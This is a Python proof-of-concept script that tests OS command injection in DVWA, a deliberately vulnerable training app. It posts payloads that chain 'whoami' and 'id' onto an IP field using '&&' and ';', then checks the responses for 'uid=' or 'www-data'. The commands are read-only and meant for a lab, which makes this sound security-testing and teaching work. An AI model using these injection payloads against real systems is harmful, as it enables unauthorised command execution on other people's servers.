#!/usr/bin/env python3
"""
cmdi_test.py — OS Command Injection PoC against DVWA (Low security level)

Uses benign, read-only commands (whoami, id) chained onto the expected
input to prove command execution — no destructive or persistent actions.

Usage:
    python cmdi_test.py --url http://localhost --cookie "PHPSESSID=xxxx; security=low"
"""

import argparse
import requests

# Benign, read-only commands only — proves execution without doing anything destructive
PAYLOADS = [
    "127.0.0.1 && whoami",
    "127.0.0.1; whoami",
    "127.0.0.1 && id",
]


def test_command_injection(base_url: str, cookies: dict) -> list:
    url = f"{base_url}/vulnerabilities/exec/"
    results = []

    for payload in PAYLOADS:
        resp = requests.post(url, data={"ip": payload, "Submit": "Submit"}, cookies=cookies)

        # Look for typical whoami/id output patterns in the response
        indicators = ["www-data", "root", "uid=", "gid="]
        matched = [ind for ind in indicators if ind in resp.text]

        results.append({
            "payload": payload,
            "matched_indicators": matched,
            "vulnerable": len(matched) > 0,
        })

    return results


def main():
    parser = argparse.ArgumentParser(description="Command Injection PoC against DVWA")
    parser.add_argument("--url", required=True, help="Base DVWA URL, e.g. http://localhost")
    parser.add_argument("--cookie", required=True, help='Cookie header, e.g. "PHPSESSID=xxxx; security=low"')
    args = parser.parse_args()

    cookies = dict(item.split("=", 1) for item in args.cookie.split("; "))

    print(f"[*] Testing Command Injection against {args.url}\n")
    results = test_command_injection(args.url, cookies)

    for r in results:
        status = "VULNERABLE" if r["vulnerable"] else "not indicated"
        print(f"Payload: {r['payload']}")
        print(f"    Result: {status} (matched: {r['matched_indicators']})\n")


if __name__ == "__main__":
    main()
